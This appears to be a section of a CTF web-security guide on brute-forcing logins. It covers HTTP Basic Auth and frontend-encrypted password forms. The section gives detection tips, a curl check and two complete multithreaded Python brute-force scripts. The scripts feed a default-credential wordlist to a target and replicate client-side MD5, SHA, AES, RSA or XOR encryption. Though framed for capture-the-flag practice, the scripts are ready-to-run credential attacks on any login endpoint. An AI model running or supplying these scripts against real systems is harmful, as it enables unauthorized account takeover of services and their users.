# CTF Web - Login Brute-Force: Basic Auth and Frontend-Encrypted Modes

#### Mode 2: HTTP Basic Auth

No CSRF, no session, no field names. The `Authorization` header is `Basic base64(user:pass)`. Success = non-401 response.

**Detection:** Browser prompts a native `username/password` dialog. DevTools shows `Authorization: Basic ...`. Server returns `WWW-Authenticate: Basic realm="..."` on 401.

**Pre-flight for Basic Auth:** `curl -I -u test:test http://target/` — if you get 401, Basic Auth is in use. A non-401 with valid creds confirms.

```python
#!/usr/bin/env python3
"""CTF HTTP Basic Auth brute-force.
1. Confirm Basic Auth with: curl -I -u test:test http://target/
2. Edit the CONFIG block below, then:  python3 brute_basic_auth.py
"""
import requests, base64
from concurrent.futures import ThreadPoolExecutor, as_completed

# >>> CONFIG — edit these <<<
TARGET     = "http://target/admin"
COMBO_FILE = "/usr/share/wordlists/metasploit/http_default_userpass.txt"
THREADS    = 10
HEADERS    = {"User-Agent": "Mozilla/5.0"}
# >>> END CONFIG <<<

def try_basic_auth(username: str, password: str) -> tuple[str, str, bool]:
    creds = base64.b64encode(f"{username}:{password}".encode()).decode()
    h = {**HEADERS, "Authorization": f"Basic {creds}"}
    try:
        r = requests.get(TARGET, headers=h, allow_redirects=False, timeout=10)
    except requests.RequestException:
        return (username, password, False)
    return (username, password, r.status_code != 401)

with open(COMBO_FILE, "r", encoding="utf-8", errors="ignore") as f:
    combos = [l.strip() for l in f if ":" in l and not l.startswith("#")]

print(f"[*] {len(combos)} combos → {TARGET} (Basic Auth)")

with ThreadPoolExecutor(max_workers=THREADS) as pool:
    futures = {pool.submit(try_basic_auth, *c.split(":", 1)): c for c in combos}
    done = 0
    for f in as_completed(futures):
        u, p, ok = f.result()
        done += 1
        if ok:
            print(f"[+] {u}:{p}")
            pool.shutdown(wait=False, cancel_futures=True)
            break
        if done % 100 == 0:
            print(f"  [{done}/{len(combos)}] ...")
    else:
        print("[-] None")
```

**Key insight:** Basic Auth is the easiest case — `base64(user:pass)` in one header, no cookie/CSRF/session, 401 vs non-401 is unambiguous (always has a `FAIL_INDICATOR` equivalent). Try before form-based login.

#### Mode 3: Frontend-Encrypted Password

JavaScript encrypts the password before POST — the server never sees plaintext. Sending raw passwords from a wordlist will never succeed.

**Detection:** DevTools → Network tab, submit a test login. If the password field in the POST body is a hex/base64 string (not plaintext), encryption is in use. Search JS bundles for `CryptoJS`, `forge`, `sjcl`, `JSEncrypt`, `SubtleCrypto`, `btoa`.

**Approach:** Run pre-flight recon → read the JS → replicate algorithm in `encrypt_password()` → run the script.

```python
#!/usr/bin/env python3
"""CTF frontend-encrypted password brute-force.
1. Run Pre-Flight Recon to inspect the POST body + failure indicator.
2. Read JS source to find the encryption, then fill in encrypt_password().
3. Edit CONFIG, then:  python3 brute_encrypted.py
"""
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

# >>> CONFIG — edit from pre-flight recon <<<
TARGET            = "http://target/login"
COMBO_FILE        = "/usr/share/wordlists/metasploit/http_default_userpass.txt"
USERNAME_FIELD    = "username"
PASSWORD_FIELD    = "password"
SUCCESS_INDICATOR = "Welcome"
FAIL_INDICATOR    = "Invalid"   # leave "" if unknown → prints all
THREADS           = 10
HEADERS = {
    "User-Agent": "Mozilla/5.0",
    "Content-Type": "application/x-www-form-urlencoded",
}
# >>> END CONFIG <<<

# ============================================================
# REPLICATE THE JS ENCRYPTION HERE (read JS source first!)
# ============================================================

def encrypt_password(plaintext: str) -> str:
    """Replicate the frontend encryption. Pick one pattern from below."""

    # --- MD5 (most common in CTF) ---
    # import hashlib
    # return hashlib.md5(plaintext.encode()).hexdigest()

    # --- MD5 + static salt ---
    # import hashlib
    # SALT = "ctf_salt_2024"  # find this in JS source
    # return hashlib.md5((plaintext + SALT).encode()).hexdigest()

    # --- SHA256 ---
    # import hashlib
    # return hashlib.sha256(plaintext.encode()).hexdigest()

    # --- base64 ---
    # import base64
    # return base64.b64encode(plaintext.encode()).decode()

    # --- CryptoJS.AES (needs key + IV from JS) ---
    # from Crypto.Cipher import AES
    # from Crypto.Util.Padding import pad
    # import base64
    # KEY = bytes.fromhex("...")  # from JS: CryptoJS.enc.Hex.parse(...)
    # IV  = bytes.fromhex("...")  # from JS: CryptoJS.enc.Hex.parse(...)
    # cipher = AES.new(KEY, AES.MODE_CBC, IV)
    # ct = cipher.encrypt(pad(plaintext.encode(), 16))
    # return base64.b64encode(ct).decode()

    # --- RSA (JSEncrypt / forge) ---
    # from Crypto.PublicKey import RSA
    # from Crypto.Cipher import PKCS1_v1_5
    # import base64
    # PUBLIC_KEY_PEM = """-----BEGIN PUBLIC KEY-----
    # ...from JS source...
    # -----END PUBLIC KEY-----"""
    # key = RSA.import_key(PUBLIC_KEY_PEM)
    # cipher = PKCS1_v1_5.new(key)
    # ct = cipher.encrypt(plaintext.encode())
    # return base64.b64encode(ct).decode()

    # --- custom XOR/rotation (read JS and replicate) ---
    # KEY = b"secret"  # hardcoded in JS
    # result = bytes(p ^ KEY[i % len(KEY)] for i, p in enumerate(plaintext.encode()))
    # return result.hex()

    return plaintext  # TODO: replace with actual encryption

# ============================================================

def try_login(username: str, password: str) -> tuple[str, str, bool]:
    session = requests.Session()
    encrypted = encrypt_password(password)
    data = {USERNAME_FIELD: username, PASSWORD_FIELD: encrypted}
    try:
        r = session.post(TARGET, data=data, headers=HEADERS,
                         allow_redirects=False, timeout=10)
    except requests.RequestException:
        return (username, password, False)
    if SUCCESS_INDICATOR and SUCCESS_INDICATOR in r.text:
        return (username, password, True)
    return (username, password, False)

with open(COMBO_FILE, "r", encoding="utf-8", errors="ignore") as f:
    combos = [l.strip() for l in f if ":" in l and not l.startswith("#")]

print(f"[*] {len(combos)} combos → {TARGET} (encrypted)")

with ThreadPoolExecutor(max_workers=THREADS) as pool:
    futures = {pool.submit(try_login, *c.split(":", 1)): c for c in combos}
    done = 0
    for f in as_completed(futures):
        u, p, ok = f.result()
        done += 1
        if ok:
            print(f"[+] {u}:{p}")
            pool.shutdown(wait=False, cancel_futures=True)
            break
        if FAIL_INDICATOR:
            if done % 100 == 0:
                print(f"  [{done}/{len(combos)}] ...")
        else:
            print(f"  [{done}] {u}:{p}")
    else:
        print("[-] None")
```

**Key insight:** The critical step is reading the JS source to understand the encryption. Search for `encrypt`/`hash`/`cipher` near the password field name. The Python `encrypt_password()` only needs to match the JS output — not the JS style.

**Common JS → Python mappings:**

| JS Library / Pattern | Python Equivalent |
|----------------------|-------------------|
| `CryptoJS.MD5(pwd).toString()` | `hashlib.md5(pwd.encode()).hexdigest()` |
| `CryptoJS.SHA256(pwd).toString()` | `hashlib.sha256(pwd.encode()).hexdigest()` |
| `CryptoJS.AES.encrypt(pwd, key, {iv})` | `pycryptodome` (`Crypto.Cipher.AES`) |
| `btoa(password)` | `base64.b64encode(pwd.encode()).decode()` |
| `forge.md.sha256.create().update(pwd)` | `hashlib.sha256(pwd.encode()).hexdigest()` |
| `new JSEncrypt(); encrypt.setPublicKey(k)` | `pycryptodome` PKCS1_v1_5 |
| Custom XOR/rotation on char codes | Replicate with `bytes()` loop |
